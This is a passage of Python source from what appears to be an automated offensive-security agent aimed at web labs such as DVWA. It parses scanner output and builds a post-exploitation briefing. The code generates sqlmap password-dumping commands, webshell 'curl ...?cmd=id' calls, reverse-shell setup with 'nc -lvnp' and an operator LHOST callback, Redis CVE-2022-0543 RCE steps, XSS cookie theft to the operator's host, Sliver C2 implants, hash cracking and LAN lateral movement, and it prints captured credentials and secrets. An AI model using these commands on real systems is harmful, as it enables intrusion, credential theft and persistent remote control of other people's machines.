    low = text.lower()
    for tok in (
        "interactsh",
        "dns interaction",
        "http interaction",
        "oob interaction",
        "received interaction",
    ):
        if tok in low:
            # Phrase as N10 OAST so note_qualifies_as_access_proof accepts it.
            return f"rce_oast_proven ({tok})"
    m = re.search(
        r"(?i)(?:command (?:executed|output)|rce (?:confirmed|proven))[^\n]{0,60}",
        text,
    )
    if m:
        return " ".join(m.group(0).split())[:120]
    return ""


def _partition_nuclei_hits(
    hits: list[str],
) -> tuple[list[str], list[str]]:
    """Split nuclei hits into (fingerprint_hits, other_template_hits)."""
    fingerprints: list[str] = []
    others: list[str] = []
    for hit in hits:
        if _nuclei_hit_is_fingerprint(hit):
            fingerprints.append(hit)
        else:
            others.append(hit)
    return fingerprints, others


def _parse_zap_alerts(output: str) -> list[str]:
    """Extract ZAP alert / FAIL / WARN lines from -zapit / -quickurl stdout."""
    alerts: list[str] = []
    seen: set[str] = set()
    for raw in (output or "").splitlines():
        line = _strip_ansi(raw).strip()
        if not line:
            continue
        compact = " ".join(line.split())
        low = compact.lower()
        # Skip pure JVM / bootstrap noise.
        if any(
            tok in low
            for tok in (
                "using jvm",
                "available memory",
                "found java",
                "flyway",
                "extensionfactory",
                "initialising view",
            )
        ):
            continue
        interesting = bool(
            re.search(
                r"(?i)\b(?:FAIL|WARN|HIGH|MEDIUM|CRITICAL|Risk|Alert|Vulnerable|"
                r"XSS|SQL Injection|Path Traversal|CSRF|Missing)\b",
                compact,
            )
        )
        if not interesting and not compact.startswith(("PASS", "FAIL", "WARN", "INFO")):
            continue
        key = compact.lower()[:140]
        if key in seen:
            continue
        seen.add(key)
        alerts.append(compact[:220])
        if len(alerts) >= 24:
            break
    return alerts


def _parse_wpscan_findings(output: str) -> list[str]:
    """Extract WPScan interesting findings (version, vulns, users) without secrets."""
    notes: list[str] = []
    seen: set[str] = set()
    for raw in (output or "").splitlines():
        line = _strip_ansi(raw).strip()
        if not line:
            continue
        compact = " ".join(line.split())
        low = compact.lower()
        if any(
            tok in low
            for tok in (
                "interesting finding",
                "wordpress version",
                "[+] wordpress",
                "vulnerability",
                "identified plugin",
                "identified theme",
                "user(s) identified",
                "xml-rpc",
                "robots.txt",
            )
        ):
            key = compact.lower()[:140]
            if key in seen:
                continue
            seen.add(key)
            notes.append(compact[:220])
        if len(notes) >= 20:
            break
    return notes


def _hydra_found_credentials(output: str) -> bool:
    """True when hydra reports a successful login (do not capture secret values)."""
    text = _strip_ansi(output or "")
    if re.search(r"(?i)login:\s*\S+\s+password:\s*\S+", text):
        return True
    lowered = text.lower()
    return "password found" in lowered or "credentials found" in lowered


def _sqlmap_confirmed_injection(output: str) -> bool:
    """True when sqlmap reports a confirmed / likely injectable parameter.

    Intentionally strict — soft phrases like bare ``parameter '`` over-claimed
    on truncated / login-redirect output.
    """
    lowered = _strip_ansi(output or "").lower()
    if not lowered or "[not executed]" in lowered:
        return False
    if any(
        marker in lowered
        for marker in (
            "does not seem to be injectable",
            "all tested parameters do not appear to be injectable",
            "not injectable",
        )
    ):
        return False
    hard = (
        "is vulnerable",
        "appears to be injectable",
        "sqlmap identified the following injection",
        "the back-end dbms is",
        "type: boolean-based",
        "type: error-based",
        "type: time-based",
        "type: union query",
    )
    if any(marker in lowered for marker in hard):
        return True
    if "parameter '" in lowered and "injectable" in lowered:
        return True
    return False


def session_cookie_names(state: SessionState) -> list[str]:
    """Cookie names observed in fingerprints (never values / secrets)."""
    names: list[str] = []
    seen: set[str] = set()
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        note = str(item.get("note", ""))
        if tag not in {
            "web_fingerprint",
            "https_fingerprint",
            "session_cookie_names",
            "auth_proven",
            "session_handle",
        }:
            continue
        for match in re.finditer(
            r"(?i)\b(?:cookies?|cookie names?)\s*[\[:=]\s*([A-Za-z0-9_,;\s-]+)",
            note,
        ):
            for part in re.split(r"[,;\s]+", match.group(1)):
                token = part.strip().strip("[]")
                if not token or len(token) < 2 or token.lower() in {"and", "with"}:
                    continue
                key = token.lower()
                if key in seen:
                    continue
                seen.add(key)
                names.append(token)
        for match in re.finditer(r"\b(PHPSESSID|security|JSESSIONID|sessionid)\b", note, re.I):
            token = match.group(1)
            key = token.lower()
            if key not in seen:
                seen.add(key)
                names.append(token)
    return names[:8]


def record_auth_session_handle(
    state: SessionState,
    *,
    source: str,
    service: str = "",
) -> None:
    """After hydra success: mark auth_proven + cookie-name handle (no secrets)."""
    upsert_finding(
        state,
        tag="auth_proven",
        source=source,
        note=f"form/basic auth proven via {service or 'hydra'}",
    )
    # N37: auth_proven unlocks post-auth dig (AuthZ/BOLA/… before pad; cookie≠Access).
    try:
        from blazar_core.session_bootstrap import trigger_post_auth_dig

        trigger_post_auth_dig(state, reason="auth_proven")
    except Exception:  # noqa: BLE001 — fail-open
        pass
    names = session_cookie_names(state)
    if names:
        upsert_finding(
            state,
            tag="session_cookie_names",
            source=source,
            note="cookie names: " + ", ".join(names),
        )
        upsert_finding(
            state,
            tag="session_handle",
            source=source,
            note=(
                "auth proven — follow-on sqlmap/XSS may use SESSION_COOKIE env "
                f"(names seen: {', '.join(names)}; values never stored)"
            ),
        )
    else:
        upsert_finding(
            state,
            tag="session_handle",
            source=source,
            note=(
                "auth proven — set SESSION_COOKIE for authenticated sqlmap/XSS follow-up "
                "(no cookie names fingerprinted yet)"
            ),
        )


def build_sqlmap_scan(target_url: str, state: SessionState | None = None) -> str:
    """CONFIRM sqlmap argv; optional ``SESSION_COOKIE`` for post-auth chaining.

    Full-offensive defaults: ``--level=2 --risk=2`` plus ``--current-user --dbs
    --passwords --dump`` for impact proof. DVWA-style GET forms get
    ``&Submit=Submit`` when missing so the app processes ``id``.

    The ``-u`` URL (and cookie) must be shell-quoted: query ``&`` is otherwise
    parsed as command-chaining punctuation by ``_parse_pipeline`` and the whole
    recipe is blocked — burning Stage 2 budget before XSS/CSRF.
    """
    url = (target_url or "").strip()
    # DVWA SQLi module requires Submit=Submit for the id parameter to run.
    if "vulnerabilities/sqli" in url.lower() and "submit=" not in url.lower():
        if "?" in url:
            if url.endswith("#"):
                url = url[:-1]
            sep = "&" if not url.endswith("?") and not url.endswith("&") else ""
            url = f"{url}{sep}Submit=Submit"
        else:
            url = f"{url}?id=1&Submit=Submit"
    cmd = (
        f"sqlmap -u {shlex.quote(url)} --batch --disable-coloring "
        f"--answers=follow=N --level=2 --risk=2 "
        f"--current-user --dbs --passwords --dump"
    )
    cookie = resolve_operator_http_cookie(state)
    if cookie:
        # Strip quotes that would break argv; shlex.quote handles spaces/;.
        safe = cookie.replace('"', "").replace("'", "")
        cmd = f"{cmd} --cookie={shlex.quote(safe)}"
    elif state is not None and "auth_proven" in {
        str(item.get("tag", "")).lower() for item in state.findings
    }:
        # Soft hint only — operator/env must supply cookie for auth.
        pass
    return cmd


def build_blazar_probe(kind: str, target_url: str) -> str:
    """CONFIRM in-process XSS/CSRF/SSRF/403 surface probe (no crashy payloads)."""
    mode = (kind or "").strip().lower() or "xss"
    if mode not in {"xss", "csrf", "ssrf", "403", "bypass403"}:
        mode = "xss"
    if mode == "bypass403":
        mode = "403"
    url = (target_url or "").strip()
    return f"blazar-probe {mode} {url}"


def build_blazar_attack(module: str, target_url: str) -> str:
    """CONFIRM in-process offensive module (N10–N19 + N20 checklist vectors)."""
    from blazar_core.attack_modules import ATTACK_MODULES

    mode = (module or "").strip().lower() or "login"
    if mode not in ATTACK_MODULES:
        mode = "login"
    url = (target_url or "").strip()
    return f"blazar-attack {mode} {url}"


def standing_listener_configured() -> bool:
    """True when BLAZAR_LHOST:BLAZAR_LPORT is set to a non-loopback listener."""
    try:
        from blazar_core.standing_access import resolve_standing_listener

        return resolve_standing_listener() is not None
    except Exception:
        return False


def standing_listener_status() -> str:
    """Short status string for offers / startup (ready / unset / unusable)."""
    try:
        from blazar_core.standing_access import standing_listener_status as _status

        return _status()
    except Exception:
        return "unknown"


def detect_exploit_intent(text: str) -> str | None:
    """Map operator phrases to attack/probe module (``use xss``, ``use ssrf``, …)."""
    from exploit_engine import detect_attack_module_intent

    return detect_attack_module_intent(text)


def is_access_howto_request(text: str) -> bool:
    """True when the operator asks how to use already-proven access."""
    from exploit_engine import is_access_howto_request as _howto

    return _howto(text)


def sqli_lab_db_uninitialized(state: SessionState) -> bool:
    """True when SQLi failed because the lab DB/table is missing (not worth re-offering)."""
    tags = _finding_tags(state)
    if "sqli_db_uninitialized" in tags:
        return True
    for item in state.findings:
        note = str(item.get("note", "")).lower()
        if "dvwa.users" in note and ("doesn't exist" in note or "does not exist" in note):
            return True
        if "table" in note and "doesn't exist" in note and "users" in note:
            return True
    return False


def access_outcome_premature(
    state: SessionState,
    playbooks: Sequence[dict[str, Any]] | None = None,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Reason Access should not be the sole Stage-2 outcome, or ``None`` if OK.

    Blocks premature Access when Stage-1 still has allowlisted auto work, the
    session has no substantive findings, or there is no recon surface and no
    foothold. Cascade/step-budget fail-closed still emits an assessment card;
    callers should skip the interactive Access offer when this returns a reason.
    """
    approved = [str(x).strip() for x in (approved_targets or ()) if str(x).strip()]
    tags = _finding_tags(state)
    ops_only = {
        "footprint_assessed",
        "footprint_anon",
        "footprint_noise",
        "footprint_quiet_applied",
    }
    substantive = {t for t in tags if t and t not in ops_only}
    attackish = {
        t
        for t in substantive
        if t.endswith("_done")
        or t.endswith("_tested")
        or t.endswith("_attack_done")
        or t
        in {
            "sqli_attack_done",
            "xss_tested",
            "csrf_tested",
            "access_proof",
            "admin_access_proven",
        }
    }
    books = list(playbooks or [])
    if books and not attackish and not foothold_proven(state):
        nxt = next_playbook_auto_command(
            state,
            books,
            approved_targets=approved,
            policy_mode="interactive",
        )
        if nxt:
            binary = command_binary(nxt) or "recon"
            # Core Stage-1 surface builders — leftover optional -sV nmap after
            # fingerprint must not block a finished Stage-2 Access handoff.
            core = {
                "dig",
                "whois",
                "whatweb",
                "blazar-headers",
                "curl",
                "gobuster",
                "feroxbuster",
            }
            if binary in core:
                return f"Stage-1 recon still open ({binary})"
            if binary == "nmap" and not (
                substantive
                & {"web_fingerprint", "http_headers", "content_paths", "open_ports"}
            ):
                return f"Stage-1 recon still open ({binary})"
    if not substantive:
        return "zero recon findings"
    if not recon_surface_ready(state) and not foothold_proven(state):
        if not attackish:
            return "no recon surface / no foothold"
    return None


def format_access_briefing(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Operator-facing 'how to get in' briefing after Stage 2.

    Proven-access lines are **final handoff steps only** (URL + creds / secret /
    one curl) — never ``re-run blazar-attack``, Footprint (R6), or evil.example
    XSS when better access exists. Rank: RCE/webshell → standing → dump/secrets
    → admin login → XSS impact last. Raw secrets are shown when proven
    (memory.jsonl remains redacted elsewhere). Web-only tip: Footprint (R6) is
    never listed under next methods (explicit ``use footprint`` only).
    """
    approved = list(approved_targets or ())
    origin = primary_web_origin(approved) or primary_assessment_target(approved) or ""
    if origin and not origin.startswith(("http://", "https://")):
        origin = f"https://{origin}"
    origin = (origin or "").rstrip("/")
    tags = _finding_tags(state)
    app_cls = (infer_app_class(state) or "").strip().lower()
    lines: list[str] = [
        "How to get in (proven access — secrets shown when proven):",
    ]
    has_any = False
    n = 0
    next_lines: list[str] = []
    next_n = 0

    def _next() -> int:
        nonlocal n
        n += 1
        return n

    def _next_method() -> int:
        nonlocal next_n
        next_n += 1
        return next_n

    # Prefer discovered login path over DVWA /login.php default.
    login_path = ""
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        note = str(item.get("note", ""))
        if tag in {"login_candidate", "login_form", "content_paths"} and "/login" in note.lower():
            m = re.search(r"(/[^\s,;:\]]*[Ll]ogin[^\s,;:\]]*)", note)
            if m:
                login_path = m.group(1).split("(")[0].strip()
                break
    if not login_path:
        for route in state.routes:
            if str(route.get("vector", "")).lower() in {"form_auth", "basic_auth"}:
                login_path = str(route.get("path", "")).strip() or ""
                if login_path:
                    break
    if not login_path and app_cls == "asp_classic":
        login_path = "/Login.asp"
    elif not login_path and app_cls == "asp_net":
        login_path = "/login.aspx"
    elif not login_path and app_cls == "dvwa":
        login_path = "/login.php"
    elif not login_path:
        login_path = "/login"

    redis_only_foothold = (
        (
            app_cls == "redis"
            or operator_redis_focus(approved)
            or bool(tags & {"redis_unauth", "redis_service", "redis_rce", "redis_dump"})
        )
        and not bool(
            tags
            & {
                "admin_access_proven",
                "login_candidate",
                "login_form",
                "hydra_form_done",
                "hydra_basic_done",
            }
        )
        and app_cls not in {"dvwa", "graphql", "rest_api"}
    )

    better_than_xss = bool(
        tags
        & {
            "webshell_rce",
            "webshell_path",
            "cmdi_rce",
            "rce_proof",
            "standing_shell_fired",
            "standing_access_proven",
            "lfi_proven",
            "sqli_dumped",
            "secret_material",
            "admin_access_proven",
            "auth_proven",
            "auth_access_proof",
            "redis_rce",
            "redis_dump",
            "hashcat_cracked",
        }
    ) or bool(extract_proven_credentials(state)) or bool(
        extract_proven_secret_snippet(state)
    )

    # --- Proven access (priority order) ---

    # 1) Webshell / RCE
    shell = _finding_note(state, "webshell_path") or _finding_note(state, "webshell_rce")
    if tags & {"webshell_rce", "webshell_path"} and shell:
        if "failed" not in shell.lower() and "blocked" not in shell.lower():
            has_any = True
            path_m = re.search(r"(/hackable/uploads/\S+\.php)", shell)
            shell_url = ""
            if path_m and origin:
                shell_url = f"{origin}{path_m.group(1)}"
            elif "http" in shell:
                url_m = re.search(r"https?://\S+\.php", shell)
                shell_url = url_m.group(0) if url_m else ""
            rce_proof = _finding_note(state, "webshell_rce") or _finding_note(
                state, "rce_proof"
            ) or ""
            lines.append(f"{_next()}. Webshell RCE — open and run one command:")
            if shell_url:
                lines.append(f"   {shell_url}")
                lines.append(f"   curl -sS '{shell_url}?cmd=id'")
            else:
                lines.append(f"   {shell[:200]}")
            if rce_proof and "uid=" in rce_proof.lower():
                lines.append(f"   Proof: {rce_proof[:160]}")

    if "cmdi_rce" in tags and not (tags & {"webshell_rce", "webshell_path"}):
        proof = _finding_note(state, "rce_proof") or _finding_note(state, "cmdi_rce")
        if proof and "failed" not in proof.lower() and "blocked" not in proof.lower():
            has_any = True
            lines.append(f"{_next()}. Command injection RCE — proven ({proof[:160]}).")
            lines.append("   Use the RCE channel already proven above (uid=/whoami).")

    if tags & {"redis_unauth", "redis_info_done", "redis_dump", "redis_rce"}:
        redis_host = primary_assessment_target(approved) or "HOST"
        if "redis_rce" in tags:
            has_any = True
            proof = (
                _finding_note(state, "redis_rce")
                or _finding_note(state, "rce_proof")
                or "uid= proven"
            )
            lines.append(
                f"{_next()}. Redis RCE (CVE-2022-0543 class) — {proof[:160]}"
            )
            lines.append(
                f"   `redis-cli -h {redis_host} -p 6379` then EVAL Lua loadlib "
                "(FLUSH/CONFIG still blocked)."
            )
        elif tags & {"redis_unauth", "redis_dump", "redis_info_done"}:
            has_any = True
            dump = _finding_note(state, "redis_dump") or ""
            lines.append(
                f"{_next()}. Redis unauthenticated access — "
                f"`redis-cli -h {redis_host} -p 6379` (PING/INFO/KEYS)."
            )
            if dump:
                lines.append(f"   Dump snippet: {dump[:180]}")
            if (
                "redis_cve_2022_0543_candidate" in tags
                or redis_cve_2022_0543_evidenced(state)
            ) and "redis_rce" not in tags:
                next_lines.append(
                    f"{_next_method()}. Redis RCE — `use redis-rce` (CONFIRM) for "
                    "Debian Lua sandbox (CVE-2022-0543 class)."
                )

    # 2) Standing reverse shell
    if tags & {"standing_shell_fired", "standing_access_proven"}:
        stand = _finding_note(state, "standing_shell_fired") or _finding_note(
            state, "standing_access_proven"
        )
        if stand and "failed" not in stand.lower() and "blocked" not in stand.lower():
            has_any = True
            lines.append(f"{_next()}. Standing reverse shell (R3) — {stand[:180]}")
            lines.append(
                "   Hold `nc -lvnp $BLAZAR_LPORT` on the operator listener "
                "(target already fired the callback)."
            )
    elif "standing_callback_failed" in tags:
        fail = _finding_note(state, "standing_callback_failed") or ""
        next_lines.append(
            f"{_next_method()}. Standing reverse shell — callback unreachable "
            f"(NAT/firewall). Prefer webshell if planted. ({fail[:120]})"
        )
    elif tags & {"cmdi_rce", "webshell_rce", "rce_proof"} and "standing_callback_failed" not in tags:
        if standing_listener_configured():
            next_lines.append(
                f"{_next_method()}. Standing reverse shell (R3) — RCE proven; fire with "
                f"`blazar-attack standing {origin or 'https://HOST/'}` (CONFIRM)."
            )
        else:
            next_lines.append(
                f"{_next_method()}. Standing reverse shell (R3) — set "
                "`export BLAZAR_LHOST=<your-ip> BLAZAR_LPORT=4444`, "
                "start `nc -lvnp 4444`, then CONFIRM "
                f"`blazar-attack standing {origin or 'https://HOST/'}`."
            )

    # 3) Dump / secrets (LFI connection string, SQLi dump, cracked hashes)
    secret = extract_proven_secret_snippet(state)
    lfi_url = ""
    for item in state.findings:
        note = str(item.get("note", ""))
        um = re.search(r"(https?://\S*Templatize\.asp\?[^\s]+)", note, re.I)
        if um:
            lfi_url = um.group(1).rstrip(").,;")
            break
        if str(item.get("tag", "")).lower() == "lfi_proven":
            im = re.search(r"item=['\"]?([^'\"\s]+)['\"]?", note, re.I)
            if im and origin:
                lfi_url = f"{origin}/Templatize.asp?item={im.group(1)}"
    if "lfi_proven" in tags or (
        "data_exfil" in tags
        and any(
            "lfi" in str(i.get("note", "")).lower()
            or "templatize" in str(i.get("note", "")).lower()
            or "file read" in str(i.get("note", "")).lower()
            or "secret" in str(i.get("note", "")).lower()
            for i in state.findings
            if str(i.get("tag", "")).lower()
            in {"lfi_proven", "data_exfil", "access_proof", "secret_material"}
        )
    ):
        proof = _finding_note(state, "lfi_proven") or _finding_note(state, "data_exfil")
        if proof and "failed" not in proof.lower():
            has_any = True
            lines.append(f"{_next()}. LFI / file read — final handoff:")
            if lfi_url:
                lines.append(f"   Open {lfi_url}")
            if secret:
                lines.append(f"   Connection string: {secret[:300]}")
            else:
                # Still show whatever dump text we have (not a re-run recipe).
                lines.append(f"   Artifact: {proof[:220]}")

    if "sqli_dumped" in tags:
        dump = _finding_note(state, "data_exfil") or _finding_note(state, "sqli_dumped")
        # Avoid double-listing the same LFI secret under SQLi dump.
        if dump and "failed" not in dump.lower() and "blocked" not in dump.lower():
            if not secret or secret[:80] not in dump:
                has_any = True
                lines.append(f"{_next()}. SQLi dump — {dump[:220]}")
    elif sqli_lab_db_uninitialized(state):
        next_lines.append(
            f"{_next_method()}. SQLi — lab DB not initialized (e.g. missing dvwa.users); "
            "skip dump until the fixture DB is set up."
        )
    elif "sqli_attack_done" in tags or "sqlmap_done" in tags:
        next_lines.append(
            f"{_next_method()}. SQLi — attempted but no dump yet."
        )

    if "hashcat_cracked" in tags:
        crack = _finding_note(state, "hashcat_cracked") or "hash cracked"
        has_any = True
        lines.append(f"{_next()}. Hashcat — cracked: {crack[:180]}")

    if (resolve_sliver_client() or resolve_sliver_server()) and (
        "sliver_implant" in tags or "sliver_listener" in tags
    ):
        has_any = True
        lines.append(
            f"{_next()}. Sliver C2 — implant/listener ready; "
            "`sliver-client` sessions (BLAZAR_LHOST)."
        )

    # 4) Admin / web login (inline secrets)
    if tags & {"admin_access_proven", "auth_proven", "auth_access_proof", "access_proof"}:
        suggest_web_login = (not redis_only_foothold) and (
            bool(tags & {"admin_access_proven", "auth_proven", "auth_access_proof"})
            or any(
                "hydra" in str(i.get("note", "")).lower()
                or "login=" in str(i.get("note", "")).lower()
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"access_proof", "proven_credentials", "admin_access_proven"}
            )
        )
        if suggest_web_login:
            has_any = True
            login_url = f"{origin}{login_path}" if origin else login_path
            creds = extract_proven_credentials(state)
            lines.append(f"{_next()}. Web login — open {login_url}")
            if creds:
                lines.append(f"   Credentials: {creds[0]} / {creds[1]}")
            else:
                # N2: never invent lab defaults (admin/password) — only session-proven.
                lines.append(
                    "   Credentials: proven this session "
                    "(check access_proof / hydra / proven_credentials notes)."
                )
            if app_cls == "dvwa" and origin and creds:
                lines.append(f"   After login: {origin}/index.php (Logout present).")

    # 5) XSS / CSRF last — only when no better access (evil.example is last resort)
    if "xss_exploited" in tags or "xss_confirmed" in tags:
        poc = _finding_note(state, "xss_session_steal_poc")
        note = (
            _finding_note(state, "xss_exploited")
            or _finding_note(state, "xss_confirmed")
            or ""
        )
        if note and "failed" not in note.lower() and "blocked" not in note.lower():
            if better_than_xss:
                next_lines.append(
                    f"{_next_method()}. XSS — sink proven"
                    + (f"; PoC: {poc[:160]}" if poc else "")
                    + " (impact only — better access listed above)."
                )
            else:
                has_any = True
                captured = _finding_note(state, "xss_session_captured")
                no_cookie = _finding_note(state, "xss_sink_no_cookie")
                if captured:
                    lines.append(
                        f"{_next()}. XSS — session auto-capture: cookies received "
                        "(operator LHOST callback)."
                    )
                    # Raw secrets OK in Access/reports.
                    cookie_snip = captured
                    if "cookies:" in captured.lower():
                        cookie_snip = captured.split("cookies:", 1)[-1].strip()
                    lines.append(f"   Cookies: {cookie_snip[:220]}")
                elif no_cookie:
                    lines.append(
                        f"{_next()}. XSS — sink proven; session auto-capture hit "
                        "with no cookie (HttpOnly-only or empty document.cookie)."
                    )
                elif "xss_capture_attempted" in tags or "xss_capture_timeout" in tags:
                    lines.append(
                        f"{_next()}. XSS — session auto-capture ran "
                        "(no callback hit; PoC aimed at operator LHOST)."
                    )
                    if poc:
                        lines.append(f"   PoC: {poc[:220]}")
                else:
                    lines.append(
                        f"{_next()}. XSS — sink proven; session-steal PoC is operator "
                        "copy-paste only (not auto-exfiltrated)."
                    )
                    if poc:
                        lines.append(f"   PoC: {poc[:220]}")
                if poc and (captured or no_cookie):
                    lines.append(f"   PoC: {poc[:220]}")

    if "csrf_exploited" in tags or "csrf_confirmed" in tags:
        csrf_note = _finding_note(state, "csrf_exploited") or _finding_note(
            state, "csrf_confirmed"
        )
        if csrf_note and "failed" not in csrf_note.lower() and "blocked" not in csrf_note.lower():
            if better_than_xss:
                next_lines.append(f"{_next_method()}. CSRF — {csrf_note[:160]}")
            else:
                has_any = True
                lines.append(f"{_next()}. CSRF — {csrf_note[:180]}")

    if tags & {"debug_console", "werkzeug_debugger"}:
        has_any = True
        dbg = "/console"
        for item in state.findings:
            note = str(item.get("note", ""))
            m = re.search(r"(?:at\s+)?(/[^\s,;)]*console[^\s,;)]*)", note, re.I)
            if m:
                dbg = m.group(1)
                break
        dbg_url = f"{origin}{dbg}" if origin else dbg
        lines.append(
            f"{_next()}. Debug console — open {dbg_url} "
            "(manual review; no automated PIN crack)."
        )

    # --- Next methods (never proven access) ---
    if foothold_proven(state) and has_lan_scope(approved):
        neighbors = in_scope_lan_neighbors(state, approved)
        if neighbors:
            next_lines.append(
                f"{_next_method()}. LAN lateral (R4) — in-SCOPE neighbors: "
                f"{', '.join(neighbors[:6])}. Type `use lateral` or CONFIRM "
                "neighbor nmap/hydra recipes."
            )
        elif "lan_hosts" not in tags:
            next_lines.append(
                f"{_next_method()}. LAN lateral (R4) — SCOPE has private IP/CIDR; "
                "run arp-scan then neighbor scans (`use lateral`)."
            )

    # Web-only Access tip: never suggest Footprint (R6) as a remaining method.
    # R6 remains available via explicit `use footprint` when the operator tasks it.

    if "hash_candidate" in tags and "hashcat_cracked" not in tags:
        next_lines.append(
            f"{_next_method()}. Hashcat offline — hash evidenced; "
            "`use hashcat` / CONFIRM GPU crack (≤100k wordlist; hydra stays for live auth)."
        )
    if (resolve_sliver_client() or resolve_sliver_server()) and not (
        "sliver_implant" in tags or "sliver_listener" in tags
    ) and (standing_listener_configured() or foothold_proven(state)):
        next_lines.append(
            f"{_next_method()}. Sliver C2 — type `use sliver` (CONFIRM daemon→mTLS→implant→sessions; "
            "set BLAZAR_LHOST). Legacy `use msf` routes here."
        )

    # local_listeners / ss is operator-box recon only — never list as access.

    if not has_any:
        dig_open = False
        try:
            from blazar_core.coverage_matrix import (
                force_seed_coverage_matrix,
                honest_exhaustion_ready,
                matrix_has_uncovered_evidence,
                untried_content_paths_remain,
            )

            force_seed_coverage_matrix(state, approved_targets=approved)
            dig_open = (
                matrix_has_uncovered_evidence(state)
                or untried_content_paths_remain(state)
                or not honest_exhaustion_ready(state)
            )
        except Exception:  # noqa: BLE001
            dig_open = False
        lines.append(
            "- No proven interactive access yet. Accept the exploit offer / CONFIRM "
            "a login or probe route, or type `routes`."
        )
        if dig_open:
            lines.append(
                "- Stage-2 dig incomplete — uncovered coverage cells / Stage-1 "
                "paths remain. Continue CONFIRM ALL walk / type `keep digging` "
                "(deep only; not honest exhaustion)."
            )
        block = web_attack_block_code(state, approved_targets=approved)
        # Prefer live gate code; also surface unlock copy when auth_wall tag remains
        # without operator cookie (suite-safe: ignore polluted env via tag+no-auth).
        if block is None and "auth_wall" in tags and not operator_http_auth_active(state):
            block = "auth_wall"
        if block is None and "empty_surface" in tags:
            block = "empty_surface"
        if block == "auth_wall":
            try:
                if not getattr(state, "n31_last_skip_reason", ""):
                    state.n31_last_skip_reason = "auth_wall"
                    from blazar_core.attribution import stamp_attribution

                    stamp_attribution(
                        state, reason="auth_wall", site="access_briefing_gate"
                    )
            except Exception:  # noqa: BLE001 — measurement only
                pass
            lines.append(
                "- Auth wall unlock (gate, not empty Access): "
                "`set_cookie <session>` / `set_auth` (or BLAZAR_HTTP_COOKIE) "
                "+ `add_scope <app-path>` — then `keep digging` under deep / CONFIRM ALL."
            )
        elif block == "empty_surface":
            lines.append(
                "- Empty surface unlock (gate, not empty Access): "
                "`add_scope` with a live app / lab instance path, then keep digging."
            )
        elif block == "http_unreachable":
            lines.append(
                "- Surface gate: http_unreachable — fix egress/proxy then retry; "
                "do not invent access."
            )
    else:
        lines.append("")
        if redis_only_foothold:
            lines.append(
                "Self-serve: redis-cli to the in-SCOPE host:6379 — "
                "no web login for Redis-only campaigns."
            )
        else:
            lines.append(
                "Self-serve: use the final steps above (URL + secrets) — "
                "no further agent module retries required for proven access."
            )
    if next_lines:
        lines.append("")
        lines.append("Next methods / open routes (not proven access):")
        lines.extend(next_lines)
    # Hard guard: Footprint (R6) must never appear in Access (web-only tip).
    text = "\n".join(
        ln
        for ln in lines
        if "Footprint" not in ln
        and "use footprint" not in ln.lower()
        and not re.search(r"(?i)\buse ids\b", ln)
    )
    proven, sep, rest = text.partition("Next methods / open routes")
    if sep:
        content = [
            ln
            for ln in rest.splitlines()
            if ln.strip() and "not proven access" not in ln.lower()
        ]
        if content:
            text = (
                proven.rstrip()
                + "\n\nNext methods / open routes (not proven access):\n"
                + "\n".join(content)
            )
        else:
            text = proven.rstrip()
    # Proven section must not tell the operator to re-run attack modules.
    proven2, sep2, rest2 = text.partition("Next methods / open routes")
    cleaned = "\n".join(
        ln
        for ln in proven2.splitlines()
        if "re-run: `blazar-attack" not in ln.lower()
        and "re-run blazar-attack" not in ln.lower()
    )
    text = cleaned + ((sep2 + rest2) if sep2 else "")
    # N47: multi-finding chain ranking (info leak → XSS → AuthZ; no invented oracles).
    try:
        from blazar_core.bug_chain import inject_bug_chain_into_briefing

        text = inject_bug_chain_into_briefing(text, state)
    except Exception:  # noqa: BLE001 — fail-open Access UX
        pass
    return text


def list_remaining_method_offers(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    limit: int = 6,
) -> list[dict[str, str]]:
    """Open / unproven attack methods the operator can still choose to run."""
    approved = list(approved_targets or ())
    origin = primary_web_origin(approved) or primary_assessment_target(approved) or ""
    if origin and not origin.startswith(("http://", "https://")):
        origin = f"https://{origin}"
    origin = (origin or "").rstrip("/") + "/" if origin else ""
    tags = _finding_tags(state)
    offers: list[dict[str, str]] = []
    executed = {" ".join(c.split()) for c in state.executed_commands}
    # No surface → no speculative residual probes (avoids ghost /login XSS after DNS fail).
    if not recon_surface_ready(state) and "admin_access_proven" not in tags and "access_proof" not in tags:
        return []
    # HTTP hung / empty / auth-wall: do not keep offering blazar-attack / web probes.
    if (
        web_attack_block_code(state, approved_targets=approved)
        and "admin_access_proven" not in tags
        and "access_proof" not in tags
    ):
        return []
    app_cls = (infer_app_class(state) or "").strip().lower()
    looks_dvwa = (
        app_cls == "dvwa"
        or "app_class_dvwa" in tags
        or any(
            "/vulnerabilities/" in str(i.get("note", "")).lower()
            for i in state.findings
        )
    )

    def add(label: str, command: str, why: str, *, ignore_executed: bool = False) -> None:
        key = " ".join((command or "").split())
        if not key:
            return
        # Proof-gated offers may re-run after classification-miss / incomplete standing.
        if not ignore_executed and key in executed:
            return
        if any(o.get("command") == command for o in offers):
            return
        offers.append({"label": label, "command": command, "why": why})

    # DVWA deterministic modules only when the app actually looks like DVWA.
    if origin and looks_dvwa and tool_binary_available("blazar-attack"):
        db_dead = sqli_lab_db_uninitialized(state)
        if "sqli_dumped" not in tags and not db_dead:
            add(
                "SQLi dump (blazar-attack / UNION)",
                build_blazar_attack("sqli", origin),
                "Dump users/hashes if the lab DB is initialized",
                ignore_executed=True,
            )
        if "cmdi_rce" not in tags:
            add(
                "Command injection RCE",
                build_blazar_attack("cmdi", origin),
                "Prove host RCE via /vulnerabilities/exec/",
                ignore_executed=True,
            )
        if "webshell_rce" not in tags:
            add(
                "File-upload webshell",
                build_blazar_attack("upload", origin),
                "Plant a lab webshell and run one command",
                ignore_executed=True,
            )
        # Prefer webshell over standing when callback already failed (NAT).
        if (
            tags & {"cmdi_rce", "webshell_rce", "rce_proof"}
            and "standing_shell_fired" not in tags
            and "standing_callback_failed" not in tags
        ):
            add(
                "Standing reverse shell (R3)",
                build_blazar_attack("standing", origin),
                (
                    "Fire target→operator reverse shell"
                    + (
                        f" ({standing_listener_status()})"
                        if standing_listener_configured()
                        else " — will prompt for BLAZAR_LHOST; start nc -lvnp first"
                    )
                ),
                ignore_executed=True,
            )
        if "xss_exploited" not in tags and "xss_confirmed" not in tags:
            add(
                "XSS session-steal PoC",
